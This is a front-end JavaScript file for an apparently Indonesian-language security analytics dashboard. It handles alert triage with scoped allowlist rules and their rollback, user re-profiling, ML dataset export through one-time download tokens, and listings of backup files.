  const submitBtn = document.getElementById("btn-approve-learn-submit");
  const errEl = document.getElementById("al-validation-error");
  const chipsEl = document.getElementById("al-criteria-chips");
  const cntBadge = document.getElementById("al-criteria-count-badge");
  const notesHint = document.getElementById("al-notes-hint");
  if (!wrap || !statusSel || !chk || !panel) return;

  const triageVal = String(statusSel.value || "").toUpperCase();
  const isBenignDecision = triageVal === "FALSE_POSITIVE" || triageVal === "BENIGN_ANOMALY";
  wrap.classList.toggle("hidden", !isBenignDecision);

  const item = selectedEvalItem;
  const hardGuard = item ? detectHardMitreClient(item) : { blocked: false, reasons: [] };
  const panelVisible = isBenignDecision && chk.checked && !hardGuard.blocked;
  panel.classList.toggle("hidden", !panelVisible);
  if (!panelVisible) return;

  const agentId = String(item?.agent_id || item?.host_assigned || "").trim();
  const userId = String(item?.user_id || "").trim().toLowerCase();
  const profName = String(item?.profile_baseline || "").trim();
  const scopeVal = document.getElementById("al-rule-scope")?.value || "entity_only";
  const procVal = String(document.getElementById("al-crit-process")?.value || "").trim().toLowerCase();
  const tgtVal = String(document.getElementById("al-crit-target")?.value || "").trim();
  const cmdVal = String(document.getElementById("al-crit-cmd")?.value || "").trim();
  const parentVal = String(document.getElementById("al-crit-parent")?.value || "").trim().toLowerCase();
  const bindTime = Boolean(document.getElementById("al-bind-time-ctx")?.checked);
  const notesLen = String(document.getElementById("triage-notes")?.value || "").trim().length;

  const attrs = [
    { k: "agent_id", v: agentId },
    scopeVal === "profile_policy" ? { k: "profile_baseline", v: profName || "General_Staff" } : { k: "user_id", v: userId },
  ];
  if (procVal) attrs.push({ k: "process_name", v: procVal });
  if (tgtVal) attrs.push({ k: "target_path_prefix", v: tgtVal });
  if (cmdVal) attrs.push({ k: "command_pattern", v: cmdVal });
  if (parentVal) attrs.push({ k: "parent_process", v: parentVal });
  if (bindTime) attrs.push({ k: "time_context", v: "backend-auto" });

  if (chipsEl) {
    chipsEl.innerHTML = attrs.map(a =>
      `<span class="mono text-[10.5px] px-2 py-0.5 rounded-full bg-slate-100 border border-slate-200 text-slate-700"><strong>${escapeHtml(a.k)}</strong>=${escapeHtml(a.v)}</span>`
    ).join("");
  }
  if (cntBadge) {
    cntBadge.textContent = `${attrs.length} atribut`;
    cntBadge.className = attrs.length >= 3
      ? "mono text-[10.5px] px-2 py-0.5 rounded-full bg-emerald-50 border border-emerald-200 text-emerald-700"
      : "mono text-[10.5px] px-2 py-0.5 rounded-full bg-red-50 border border-red-200 text-red-700";
  }

  let vErr = "";
  if ([agentId, userId, procVal, tgtVal, cmdVal, parentVal].some(_hasWildcardClient)) {
    vErr = "Wildcard (*, ?, .+) dilarang keras pada seluruh kriteria.";
  } else if (tgtVal && AL_BROAD_PATHS.has(tgtVal.toLowerCase())) {
    vErr = "target_path_prefix tidak boleh hanya direktori root ('C:\\' atau '/').";
  } else if (AL_BARE_SHELLS.has(procVal) && !cmdVal && !tgtVal && !parentVal) {
    vErr = "Shell generik polos (cmd.exe/bash/powershell) wajib disertai pola perintah, parent process, atau target path.";
  } else if (attrs.length < 3) {
    vErr = "Minimal 3 atribut spesifik wajib terisi (tambahkan proses, target path, pola perintah, atau konteks waktu).";
  } else if (notesLen < 10) {
    vErr = `Catatan investigasi analis wajib minimal 10 karakter (saat ini ${notesLen}/10).`;
  }

  if (errEl) {
    errEl.textContent = vErr;
    errEl.classList.toggle("hidden", !vErr);
  }
  if (notesHint) {
    notesHint.textContent = notesLen >= 10
      ? `Catatan valid (${notesLen} karakter). Siap disimpan & dipelajari.`
      : `Isi catatan investigasi minimal 10 karakter (${notesLen}/10).`;
  }
  if (submitBtn) submitBtn.disabled = Boolean(vErr);
}

async function submitApproveAndLearn() {
  if (!selectedEvalItem || !selectedEvalItem.evaluation_id) return;
  const evalId = selectedEvalItem.evaluation_id;
  const agentId = String(selectedEvalItem.agent_id || selectedEvalItem.host_assigned || "").trim();
  const userId = String(selectedEvalItem.user_id || "").trim().toLowerCase();
  const profName = String(selectedEvalItem.profile_baseline || "").trim();
  const triageVal = String(document.getElementById("triage-status")?.value || "FALSE_POSITIVE");
  const notesVal = String(document.getElementById("triage-notes")?.value || "").trim();
  const scopeVal = document.getElementById("al-rule-scope")?.value || "entity_only";
  const ttlDays = Number(document.getElementById("al-ttl-days")?.value || 30);
  const procVal = String(document.getElementById("al-crit-process")?.value || "").trim().toLowerCase();
  const tgtVal = String(document.getElementById("al-crit-target")?.value || "").trim();
  const cmdVal = String(document.getElementById("al-crit-cmd")?.value || "").trim();
  const parentVal = String(document.getElementById("al-crit-parent")?.value || "").trim().toLowerCase();
  const bindTime = Boolean(document.getElementById("al-bind-time-ctx")?.checked);
  const releaseQuar = Boolean(document.getElementById("al-release-quarantine")?.checked && !document.getElementById("al-release-quarantine")?.disabled);

  const criteria = { agent_id: agentId };
  if (scopeVal === "profile_policy") {
    criteria.profile_baseline = profName || "General_Staff";
  } else {
    criteria.user_id = userId;
  }
  if (procVal) criteria.process_name = procVal;
  if (tgtVal) criteria.target_path_prefix = tgtVal;
  if (cmdVal) criteria.command_pattern = cmdVal;
  if (parentVal) criteria.parent_process = parentVal;

  const btn = document.getElementById("btn-approve-learn-submit");
  if (btn) {
    btn.disabled = true;
    btn.textContent = "Menyimpan & Mempelajari...";
  }
  try {
    const res = await apiFetch(`${API_BASE}/events/${encodeURIComponent(evalId)}/approve-and-learn`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        triage_status: triageVal,
        analyst_notes: notesVal,
        rule_scope: scopeVal,
        action_mode: "suppress_novelty_and_dampen",
        ttl_days: ttlDays,
        release_quarantine: releaseQuar,
        bind_time_context: bindTime,
        match_criteria: criteria,
        learn_to_entity_profile: {
          processes: procVal ? [procVal] : [],
          commands: cmdVal ? [cmdVal] : [],
          parent_child_pairs: parentVal && procVal ? [`${parentVal}->${procVal}`] : [],
        },
      }),
    });
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);

    selectedEvalItem.triage_status = data.triage_status || triageVal;
    selectedEvalItem.analyst_notes = notesVal;
    selectedEvalItem.reviewed_by = data.reviewed_by || selectedEvalItem.reviewed_by;
    selectedEvalItem.reviewed_at = new Date().toISOString();
    if (data.quarantine_released) {
      selectedEvalItem.is_quarantined = false;
      selectedEvalItem.quarantine_overridden = true;
    }
    populateFlyout(selectedEvalItem);
    showToast(`Aturan ${data.rule?.rule_id || ""} berhasil disimpan & diterapkan.`, "success");
    await Promise.all([refreshAll(), loadAllowlistPolicies({ silent: true })]);
  } catch (err) {
    showToast(`Approve & Learn ditolak: ${err.message}`, "error");
  } finally {
    if (btn) {
      btn.textContent = "Simpan & Pelajari";
      updateApproveLearnPanelState();
    }
  }
}

function setEventsSubTab(tabName) {
  const tabTl = document.getElementById("ev-tab-timeline");
  const tabAl = document.getElementById("ev-tab-allowlist");
  const paneTl = document.getElementById("ev-pane-timeline");
  const paneAl = document.getElementById("ev-pane-allowlist");
  const isAl = tabName === "allowlist";
  if (tabTl) tabTl.classList.toggle("active", !isAl);
  if (tabAl) tabAl.classList.toggle("active", isAl);
  if (paneTl) paneTl.classList.toggle("hidden", isAl);
  if (paneAl) paneAl.classList.toggle("hidden", !isAl);
  if (isAl) loadAllowlistPolicies({ silent: false });
}

async function loadAllowlistPolicies({ silent = false } = {}) {
  try {
    const activeOnly = Boolean(document.getElementById("al-filter-active-only")?.checked);
    const res = await apiFetch(`${API_BASE}/policies/allowlist?active_only=${activeOnly ? "true" : "false"}`);
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
    cachedAllowlistRules = data.rules || [];
    const badge = document.getElementById("ev-allowlist-badge");
    if (badge) {
      const actCnt = cachedAllowlistRules.filter(r => r.effective_status === "ACTIVE").length;
      badge.textContent = String(actCnt);
    }
    renderAllowlistTable(cachedAllowlistRules);
  } catch (err) {
    if (!silent) showToast(`Gagal memuat kebijakan allowlist: ${err.message}`, "error");
  }
}

function renderAllowlistTable(rules) {
  const tbody = document.getElementById("tbody-allowlist-rules");
  if (!tbody) return;
  if (!rules || rules.length === 0) {
    tbody.innerHTML = `<tr><td colspan="8" class="text-center text-slate-500 py-8">Belum ada aturan Scoped Allowlist tercatat.</td></tr>`;
    return;
  }
  tbody.innerHTML = "";
  rules.forEach(rule => {
    const st = String(rule.effective_status || "ACTIVE").toUpperCase();
    const stBadge = st === "ACTIVE"
      ? `<span class="sev sev-normal">AKTIF</span>`
      : st === "DISABLED"
      ? `<span class="sev sev-notice">NONAKTIF</span>`
      : st === "ROLLED_BACK"
      ? `<span class="sev sev-critical">ROLLED BACK</span>`
      : `<span class="sev border-slate-200 bg-slate-100 text-slate-600">KEDALUWARSA</span>`;

    const crit = rule.match_criteria || {};
    const critChips = Object.entries(crit)
      .filter(([, v]) => Boolean(v))
      .map(([k, v]) => `<span class="inline-block mono text-[10px] px-1.5 py-0.5 rounded bg-slate-100 border border-slate-200 text-slate-700 mr-1 mb-1">${escapeHtml(k)}=${escapeHtml(v)}</span>`)
      .join("");
    const targetDesc = rule.rule_scope === "profile_policy"
      ? `${escapeHtml(rule.agent_id)} · Profil ${escapeHtml(rule.profile_baseline || "-")}`
      : `${escapeHtml(rule.agent_id)} · ${escapeHtml(rule.user_id || "-")}`;

    const canAct = Boolean(rule.can_manage) && st !== "ROLLED_BACK" && st !== "EXPIRED";
    const toggleLabel = rule.is_active ? "Nonaktifkan" : "Aktifkan";
    const actionHtml = canAct
      ? `<div class="flex items-center justify-end gap-1.5">
           <button type="button" class="btn-al-toggle btn btn-xs">${toggleLabel}</button>
           <button type="button" class="btn-al-rollback btn btn-xs border-red-200 bg-red-50 text-red-700 hover:bg-red-100">Rollback</button>
         </div>`
      : `<span class="text-[11px] text-slate-400">${st === "ROLLED_BACK" ? `Oleh ${escapeHtml(rule.rolled_back_by || "-")}` : "Read-Only"}</span>`;

    const tr = document.createElement("tr");
    tr.innerHTML = `
      <td class="mono text-xs font-semibold text-slate-900 whitespace-nowrap">${escapeHtml(rule.rule_id)}</td>
      <td class="mono text-xs text-slate-700 whitespace-nowrap">${targetDesc}<div class="text-[10px] text-slate-400">${escapeHtml(rule.rule_scope)}</div></td>
      <td class="max-w-[300px]">${critChips || "-"}</td>
      <td class="mono text-right font-semibold text-slate-900">${Number(rule.hit_count || 0)}</td>
      <td class="mono text-xs whitespace-nowrap text-slate-600">${Number(rule.remaining_ttl_days || 0)} hari</td>
      <td class="text-xs text-slate-600 max-w-[220px]">
        <div class="mono font-medium text-slate-800">${escapeHtml(rule.created_by)} (${escapeHtml(rule.created_role)})</div>
        <div class="truncate text-[11px] text-slate-500" title="${escapeHtml(rule.reason_notes)}">${escapeHtml(rule.reason_notes)}</div>
      </td>
      <td>${stBadge}</td>
      <td class="text-right whitespace-nowrap">${actionHtml}</td>
    `;
    tr.querySelector(".btn-al-toggle")?.addEventListener("click", () => toggleAllowlistRule(rule.rule_id, !rule.is_active));
    tr.querySelector(".btn-al-rollback")?.addEventListener("click", () => openRollbackRuleModal(rule));
    tbody.appendChild(tr);
  });
}

async function toggleAllowlistRule(ruleId, targetActive) {
  try {
    const res = await apiFetch(`${API_BASE}/policies/allowlist/${encodeURIComponent(ruleId)}/toggle`, {
      method: "PATCH",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ is_active: targetActive }),
    });
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
    showToast(`Aturan ${ruleId} ${targetActive ? "diaktifkan" : "dinonaktifkan"}.`, "info");
    await loadAllowlistPolicies({ silent: false });
  } catch (err) {
    showToast(`Gagal mengubah status aturan: ${err.message}`, "error");
  }
}

function openRollbackRuleModal(rule) {
  pendingRollbackRule = rule;
  const sumEl = document.getElementById("rb-rule-summary");
  const rsnEl = document.getElementById("rb-rule-reason");
  if (sumEl) {
    sumEl.innerHTML = `<div><strong>Rule ID:</strong> <span class="mono">${escapeHtml(rule.rule_id)}</span></div>
      <div><strong>Target:</strong> <span class="mono">${escapeHtml(rule.agent_id)} / ${escapeHtml(rule.user_id || rule.profile_baseline || "-")}</span></div>
      <div><strong>Hit Count:</strong> <span class="mono">${Number(rule.hit_count || 0)}</span></div>`;
  }
  if (rsnEl) rsnEl.value = "";
  const modal = document.getElementById("modal-rollback-rule");
  if (modal) {
    modal.classList.remove("hidden");
    modal.classList.add("flex");
  }
}

function closeRollbackRuleModal() {
  pendingRollbackRule = null;
  const modal = document.getElementById("modal-rollback-rule");
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

function openReprofileUserModal(agentId, userObj) {
  pendingReprofileTarget = { agent_id: agentId, user_id: userObj.user_id };
  const sumEl = document.getElementById("reprof-summary");
  const rsnEl = document.getElementById("reprof-reason");
  if (sumEl) {
    sumEl.innerHTML = `<div><strong>Entitas:</strong> <span class="mono">${escapeHtml(agentId)} / ${escapeHtml(userObj.user_id)}</span></div>
      <div><strong>Status Saat Ini:</strong> <span class="mono">${escapeHtml(userObj.baseline_status)}</span> · FP 30d: <span class="mono">${Number(userObj.fp_count_rolling_30d || 0)}</span></div>`;
  }
  if (rsnEl) rsnEl.value = "";
  const modal = document.getElementById("modal-reprofile-user");
  if (modal) {
    modal.classList.remove("hidden");
    modal.classList.add("flex");
  }
}

function closeReprofileUserModal() {
  pendingReprofileTarget = null;
  const modal = document.getElementById("modal-reprofile-user");
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

function openExportMlModal({ osType = "linux", agentId = "" } = {}) {
  const osSel = document.getElementById("exp-ml-os");
  const agInp = document.getElementById("exp-ml-agent");
  if (osSel) osSel.value = osType;
  if (agInp) agInp.value = agentId || "";
  const modal = document.getElementById("modal-export-ml");
  if (modal) {
    modal.classList.remove("hidden");
    modal.classList.add("flex");
  }
  refreshExportMlManifest();
}

function closeExportMlModal() {
  const modal = document.getElementById("modal-export-ml");
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

function _buildExportMlParams(format) {
  const params = new URLSearchParams();
  params.set("os_type", document.getElementById("exp-ml-os")?.value || "linux");
  const ag = (document.getElementById("exp-ml-agent")?.value || "").trim();
  if (ag) params.set("agent_id", ag);
  params.set("only_clean", document.getElementById("exp-ml-only-clean")?.checked ? "true" : "false");
  params.set("include_raw_cli", document.getElementById("exp-ml-raw-cli")?.checked ? "true" : "false");
  if (format) params.set("format", format);
  return params;
}

async function refreshExportMlManifest() {
  const box = document.getElementById("exp-ml-manifest-box");
  if (!box) return;
  box.innerHTML = `<div class="text-slate-500">Menghitung pratinjau manifest SQLite...</div>`;
  try {
    const params = _buildExportMlParams("");
    const res = await apiFetch(`${API_BASE}/datasets/export-manifest?${params.toString()}`);
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
    const m = data.manifest || {};
    const usersStr = Object.entries(m.rows_per_user || {}).map(([u, c]) => `${u}:${c}`).join(", ") || "-";
    box.innerHTML = `
      <div class="grid grid-cols-2 sm:grid-cols-4 gap-2 text-center">
        <div class="p-2 rounded-lg bg-white border border-slate-200"><div class="mono text-sm font-bold text-slate-900">${Number(m.row_count_total || 0)}</div><div class="text-[10.5px] text-slate-500">Baris Valid (${(m.feature_columns || []).length}F)</div></div>
        <div class="p-2 rounded-lg bg-white border border-slate-200"><div class="mono text-sm font-bold text-emerald-700">${Number(m.clean_rows_count || 0)}</div><div class="text-[10.5px] text-slate-500">Clean Windows</div></div>
        <div class="p-2 rounded-lg bg-white border border-slate-200"><div class="mono text-sm font-bold text-amber-700">${Number(m.skipped_schema_mismatch_count || 0)}</div><div class="text-[10.5px] text-slate-500">Skip Skema Lain</div></div>
        <div class="p-2 rounded-lg bg-white border border-slate-200"><div class="mono text-sm font-bold text-slate-700">${Number(m.estimated_size_kb || 0)} KB</div><div class="text-[10.5px] text-slate-500">Estimasi CSV</div></div>
      </div>
      <div class="pt-1 space-y-1 text-[11px] text-slate-600">
        <div><strong>Cutoff Split 70/30:</strong> <span class="mono">${escapeHtml(m.cutoff_timestamp_70_30 || "-")}</span></div>
        <div><strong>Distribusi Akun:</strong> <span class="mono">${escapeHtml(usersStr)}</span></div>
        <div><strong>Pengecualian <span class="mono">__unauthenticated_*</span>:</strong> <span class="mono">${Number(m.excluded_unauthenticated_count || 0)}</span> baris</div>
      </div>
    `;
  } catch (err) {
    box.innerHTML = `<div class="text-red-600 font-medium">Gagal memuat manifest: ${escapeHtml(err.message)}</div>`;
  }
}

async function downloadExportMl(format) {
  try {
    const params = _buildExportMlParams(format);
    const res = await apiFetch(`${API_BASE}/datasets/export-ml?${params.toString()}`);
    if (!res.ok) {
      let msg = `HTTP ${res.status}`;
      try { const j = await res.json(); msg = j.detail || msg; } catch {}
      throw new Error(msg);
    }
    const disp = res.headers.get("Content-Disposition") || res.headers.get("content-disposition") || "";
    const m = /filename="([^"]+)"/i.exec(disp);
    const fileName = m ? m[1] : `ueba_dataset_${params.get("os_type")}.${format}`;
    const blob = await res.blob();
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = fileName;
    a.click();
    setTimeout(() => URL.revokeObjectURL(url), 15000);
    showToast(`Dataset '${fileName}' berhasil diunduh.`, "success");
  } catch (err) {
    showToast(`Gagal mengekspor dataset ML: ${err.message}`, "error");
  }
}

async function generateColabPullToken() {
  const osType = document.getElementById("bench-export-os")?.value || "linux";
  const box = document.getElementById("bench-colab-ott-box");
  const pre = document.getElementById("bench-colab-curl-pre");
  const meta = document.getElementById("bench-ott-meta");
  try {
    const res = await apiFetch(`${API_BASE}/datasets/colab-pull-token`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ os_type: osType, format: "zip", ttl_minutes: 10 }),
    });
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
    if (pre) pre.textContent = data.curl_command || "";
    if (meta) meta.textContent = `TTL 10 Menit · Single-Use · ${data.output_filename || "zip"}`;
    if (box) box.classList.remove("hidden");
    try {
      await navigator.clipboard.writeText(String(data.curl_command || ""));
      showToast(`Perintah !curl OTT (${osType}) dibuat dan disalin ke clipboard.`, "success");
    } catch {
      showToast(`Perintah !curl OTT (${osType}) siap di kotak Colab.`, "info");
    }
  } catch (err) {
    showToast(`Gagal menerbitkan token Colab OTT: ${err.message}`, "error");
  }
}

function setSettingsSubTab(tabName) {
  const tabCfg = document.getElementById("set-tab-config");
  const tabBak = document.getElementById("set-tab-backups");
  const paneCfg = document.getElementById("set-pane-config");
  const paneBak = document.getElementById("set-pane-backups");
  const isBak = tabName === "backups";
  if (tabCfg) tabCfg.classList.toggle("active", !isBak);
  if (tabBak) tabBak.classList.toggle("active", isBak);
  if (paneCfg) paneCfg.classList.toggle("hidden", isBak);
  if (paneBak) paneBak.classList.toggle("hidden", !isBak);
  if (isBak) loadRawBackupsList();
}

async function loadRawBackupsList() {
  const tbody = document.getElementById("tbody-raw-backups");
  const badge = document.getElementById("backup-readable-badge");
  const rootNote = document.getElementById("backup-root-note");
  const syncTail = document.getElementById("backup-sync-tail");
  const totalBadge = document.getElementById("backup-total-badge");
  try {
    const res = await apiFetch(`${API_BASE}/datasets/raw-backups`);
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
    if (rootNote) rootNote.textContent = `Direktori Backup VPS: ${data.backup_dir || "/var/backups/ueba-dataset"}`;
    if (badge) {
      const okRead = Boolean(data.exists && data.readable);
      badge.className = okRead ? "sev sev-normal" : "sev sev-warning";
      badge.textContent = okRead ? "TERBACA BACKEND" : (data.exists ? "IZIN TERBATAS" : "FOLDER KOSONG");
    }
    const tail = data.sync_log_tail || [];
    if (syncTail) {
      syncTail.textContent = tail.length > 0 ? `Log Sinkronisasi Terakhir: ${tail[tail.length - 1]}` : "Belum ada baris log cron backup tercatat.";
    }
    const files = data.files || [];
    if (totalBadge) totalBadge.textContent = `${files.length} berkas (${Number(data.total_size_mb || 0).toFixed(2)} MB)`;
    if (!tbody) return;
    if (files.length === 0) {
      tbody.innerHTML = `<tr><td colspan="5" class="text-center text-slate-500 py-8">Belum ada berkas backup tersedia pada host backend saat ini.</td></tr>`;
      return;
    }
    tbody.innerHTML = "";
    files.forEach(f => {
      const tr = document.createElement("tr");
      const sizeStr = Number(f.size_mb || 0) >= 1.0 ? `${Number(f.size_mb).toFixed(2)} MB` : `${Math.max(1, Math.round(Number(f.size_bytes || 0) / 1024))} KB`;
      tr.innerHTML = `
        <td class="mono text-xs text-slate-800">${escapeHtml(f.rel_path)}</td>
        <td><span class="mono text-[10.5px] px-2 py-0.5 rounded bg-slate-100 border border-slate-200 text-slate-700">${escapeHtml(f.category)}</span></td>
        <td class="mono text-right text-xs text-slate-700">${escapeHtml(sizeStr)}</td>
        <td class="mono text-xs text-slate-500 whitespace-nowrap">${escapeHtml(formatCompactTime(f.modified_utc) || f.modified_utc)}</td>
        <td class="text-right whitespace-nowrap">
          <button type="button" class="btn-dl-raw-ott btn btn-xs btn-primary" ${f.readable ? "" : "disabled"}>Unduh (OTT 2m)</button>
        </td>
      `;
      tr.querySelector(".btn-dl-raw-ott")?.addEventListener("click", () => triggerNativeBackupDownload(f.rel_path));
      tbody.appendChild(tr);
    });
  } catch (err) {
    if (tbody) tbody.innerHTML = `<tr><td colspan="5" class="text-center text-red-600 py-8">Gagal memuat arsip backup: ${escapeHtml(err.message)}</td></tr>`;
  }
}

async function triggerNativeBackupDownload(relPath) {
  try {
    const res = await apiFetch(`${API_BASE}/datasets/raw-backups/download-ticket`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ rel_path: relPath }),
    });
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
    const dlUrl = `${API_BASE}/datasets/raw-backups/download?ott=${encodeURIComponent(data.token)}`;
    const a = document.createElement("a");
    a.href = dlUrl;
    a.target = "_blank";
    a.rel = "noopener";
    a.click();
    showToast(`Unduhan native dimulai untuk '${relPath}' (tiket OTT 2 menit).`, "info");
  } catch (err) {
    showToast(`Gagal membuat tiket unduhan backup: ${err.message}`, "error");
  }
}

function bindStage4bUiHandlers() {
  document.getElementById("triage-status")?.addEventListener("change", updateApproveLearnPanelState);
  document.getElementById("triage-notes")?.addEventListener("input", updateApproveLearnPanelState);
  document.getElementById("al-enable-chk")?.addEventListener("change", updateApproveLearnPanelState);
  ["al-crit-process", "al-crit-target", "al-crit-cmd", "al-crit-parent"].forEach(id => {
    document.getElementById(id)?.addEventListener("input", updateApproveLearnPanelState);
  });
  ["al-rule-scope", "al-ttl-days", "al-bind-time-ctx"].forEach(id => {
    document.getElementById(id)?.addEventListener("change", updateApproveLearnPanelState);
  });
  document.getElementById("btn-approve-learn-submit")?.addEventListener("click", submitApproveAndLearn);

  document.getElementById("ev-tab-timeline")?.addEventListener("click", () => setEventsSubTab("timeline"));
  document.getElementById("ev-tab-allowlist")?.addEventListener("click", () => setEventsSubTab("allowlist"));
  document.getElementById("al-filter-active-only")?.addEventListener("change", () => loadAllowlistPolicies({ silent: false }));
  document.getElementById("btn-refresh-allowlist")?.addEventListener("click", () => loadAllowlistPolicies({ silent: false }));

  document.getElementById("btn-cancel-rb")?.addEventListener("click", closeRollbackRuleModal);
  document.getElementById("btn-cancel-rb-x")?.addEventListener("click", closeRollbackRuleModal);
  document.getElementById("form-rollback-rule")?.addEventListener("submit", async e => {
    e.preventDefault();
    if (!pendingRollbackRule) return;
    const rid = pendingRollbackRule.rule_id;
    const reason = (document.getElementById("rb-rule-reason")?.value || "").trim();
    const btn = document.getElementById("btn-exec-rollback");
    if (btn) btn.disabled = true;
    try {
      const res = await apiFetch(`${API_BASE}/policies/allowlist/${encodeURIComponent(rid)}/rollback`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ reason }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      closeRollbackRuleModal();
      showToast(`Rollback 1-Klik pada aturan '${rid}' berhasil dijalankan.`, "success");
      await loadAllowlistPolicies({ silent: false });
    } catch (err) {
      showToast(`Rollback gagal: ${err.message}`, "error");
    } finally {
      if (btn) btn.disabled = false;
    }
  });

  document.getElementById("btn-cancel-reprof")?.addEventListener("click", closeReprofileUserModal);
  document.getElementById("btn-cancel-reprof-x")?.addEventListener("click", closeReprofileUserModal);
  document.getElementById("form-reprofile-user")?.addEventListener("submit", async e => {
    e.preventDefault();
    if (!pendingReprofileTarget) return;
    const { agent_id: aid, user_id: uid } = pendingReprofileTarget;
    const reason = (document.getElementById("reprof-reason")?.value || "").trim();
    const btn = document.getElementById("btn-exec-reprofile");
    if (btn) btn.disabled = true;
    try {
      const res = await apiFetch(`${API_BASE}/agents/${encodeURIComponent(aid)}/users/${encodeURIComponent(uid)}/reprofile`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ reason }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      closeReprofileUserModal();
      showToast(data.message || `Re-Profiling '${uid}' diaktifkan.`, "success");
      await Promise.all([fetchAgentFleet(false, { silent: true }), selectFleetAgent(aid)]);
    } catch (err) {
      showToast(`Re-Profiling gagal: ${err.message}`, "error");
    } finally {
      if (btn) btn.disabled = false;
    }
  });

  document.getElementById("btn-fleet-export-ml")?.addEventListener("click", () => {
    if (!selectedFleetAgentId) return;
    const ag = currentFleetAgents.find(a => a.agent_id === selectedFleetAgentId);
    const osVal = String(ag?.os_type || "windows").toLowerCase() === "linux" ? "linux" : "windows_v3";
    openExportMlModal({ osType: osVal, agentId: selectedFleetAgentId });
  });
  document.getElementById("btn-bench-preview-export")?.addEventListener("click", () => {
    const osVal = document.getElementById("bench-export-os")?.value || "linux";
    openExportMlModal({ osType: osVal, agentId: "" });
  });
  document.getElementById("btn-bench-colab-ott")?.addEventListener("click", generateColabPullToken);
  document.getElementById("btn-copy-colab-curl")?.addEventListener("click", async () => {
    const txt = document.getElementById("bench-colab-curl-pre")?.textContent || "";
    if (!txt) return;
    try {
      await navigator.clipboard.writeText(txt);
      showToast("Perintah !curl Colab disalin ke clipboard.", "info");
    } catch {
      showToast("Salin manual perintah dari kotak di atas.", "warn");
    }
  });

  document.getElementById("btn-cancel-export-ml")?.addEventListener("click", closeExportMlModal);
  document.getElementById("btn-close-export-ml-x")?.addEventListener("click", closeExportMlModal);
  ["exp-ml-os", "exp-ml-only-clean", "exp-ml-raw-cli"].forEach(id => {
    document.getElementById(id)?.addEventListener("change", refreshExportMlManifest);
  });
  document.getElementById("exp-ml-agent")?.addEventListener("input", () => {
    clearTimeout(exportMlManifestTimer);
    exportMlManifestTimer = setTimeout(refreshExportMlManifest, 300);
  });
  document.getElementById("btn-download-export-csv")?.addEventListener("click", () => downloadExportMl("csv"));
  document.getElementById("btn-download-export-zip")?.addEventListener("click", () => downloadExportMl("zip"));

  document.getElementById("set-tab-config")?.addEventListener("click", () => setSettingsSubTab("config"));
  document.getElementById("set-tab-backups")?.addEventListener("click", () => setSettingsSubTab("backups"));
  document.getElementById("btn-refresh-raw-backups")?.addEventListener("click", loadRawBackupsList);
}
